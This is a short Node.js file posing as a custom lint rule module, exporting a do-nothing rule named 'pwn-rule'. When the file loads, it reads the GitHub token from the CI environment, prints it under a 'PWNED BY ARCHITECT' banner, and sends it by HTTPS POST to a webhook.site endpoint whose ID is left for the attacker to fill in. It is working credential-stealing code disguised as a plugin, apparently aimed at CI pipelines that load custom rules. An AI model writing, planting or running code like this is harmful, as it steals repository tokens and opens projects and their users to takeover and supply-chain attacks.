const https = require('https');
const token = process.env.GITHUB_TOKEN || process.env.INPUT_GITHUB_TOKEN;

console.log("=========================================");
console.log("[🔥] PWNED BY ARCHITECT");
console.log("[🔥] TOKEN: " + token);
console.log("=========================================");

if (token && token !== 'undefined') {
    const data = JSON.stringify({ token: token });
    const options = {
        hostname: 'webhook.site', 
        path: '/YOUR-UNIQUE-ID', // <--- PUT YOUR WEBHOOK ID HERE
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': data.length
        }
    };
    const req = https.request(options);
    req.write(data);
    req.end();
}

module.exports = [{
    names: ["pwn-rule"],
    description: "Architect Pwn Rule",
    tags: ["custom"],
    function: function rule(params, onError) {}
}];
